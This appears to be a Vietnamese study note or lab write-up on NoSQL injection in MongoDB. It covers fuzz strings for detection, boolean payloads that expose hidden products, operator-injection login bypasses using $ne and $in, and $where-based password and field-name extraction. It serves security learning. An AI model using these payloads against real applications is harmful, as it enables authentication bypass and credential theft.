<H1 style="color:Red;text-align: center">No SQL Injection</H1>

## 📑 MỤC LỤC

**1. NO SQL Injection**
- [1.1. Syntax injection](#11-syntax-injection)
- [1.2. Operator injection](#12-operator-injection)
- [1.3. Trích xuất DATA](#13-trích-xuất-data)

# **1. NO SQL Injection**

## **1.1. Syntax injection**
### **1. Phát hiện Syntax injection trong MongoDB**
VD: 1 web hthi các category khác nhau  
`URL`: https://insecure-website.com/product/lookup?category=fizzy

=> Web gửi 1 truy vấn JSON để lấy SP: `this.category == 'fizzy'`
```js
- Đoán dạng code của bài này:
db.collection('category').find({
  $where: "this.category == '" + input + "'"
});
```
> **fuzz string:**
```text
'"`{
;$Foo}
$Foo \xYZ
```
=> SD chuỗi trên để xem response của web:
```
- Encode: URL
https://insecure-website.com/product/lookup?category='%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00

- Chèn qua JSON:
'\"`{\r;$Foo}\n$Foo \\xYZ\u0000
```
### **2. Check tác động với ĐK Boolean**
```text
Payload:

' && 0 && 'x          <- DK sai web ko hthi SP nào 
=> URL Encode: '+%26%26+0+%26%26+'x  

' && 1 && 'x        <- ĐK đúng web hthi SP bthg
=> URL Encode: '+%26%26+1+%26%26+'x
```
> => Hthi all SP(cả SP ch phát hành):

**Payload:**
```text
'||'1'=='1
URL Encode: category=fizzy%27%7c%7c%27%31%27%3d%3d%27%31

=> this.category == 'fizzy'||'1'=='1'
```
## **1.2. Operator injection**
Các toán tử truy vấn MongoDB:
- $where - Tìm các Document thỏa mãn biểu thức JS.
- $ne - Khớp với all value != 1 value đc chỉ định.
- $in - Khớp với all value đc chỉ định trong 1 mảng.
- $regex - Chọn các Document có value khớp với biểu thức chính quy được chỉ định.

**1. Phát hiện Operator injection in MongoDB**

VD: Web chấp nhận username, pass trong body của 1 request POST
`{"username":"wiener","password":"peter"}`

=> Login với tư cách user đầu tiên - vì k có user nào có tên là invalid
```
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
```
**=> Nhắm vào 1 TK nếu đã bt tên user:**
```
{"username":{"$in":["admin","administrator","superadmin"]},
"password":{"$ne":""}}
```
## **1.3. Trích xuất DATA**
### **1. Trích xuất data**

VD1: Truy vấn NOSQL với users: `{"$where":"this.username == 'admin'"}`

- SD $where -> có thể trèn các hàm JS để trả về data nhạy cảm:
```JS
admin' && this.password[0] == 'a' || 'a'=='b
admin' && this.password.match(/\d/) || 'a'=='b  
``` 
### **2. Chèn toán tử**
VD: body của POST
`{"username":"wiener","password":"peter"}`

- Ktra chèn đc toán tử k
```
{"username":"wiener","password":"peter", "$where":"0"}
{"username":"wiener","password":"peter", "$where":"1"}
```

- Trích xuất Filename:
SD `key()` để trích xuất
```
"$where":"Object.keys(this)[0].match('^.{0}a.*')"
```




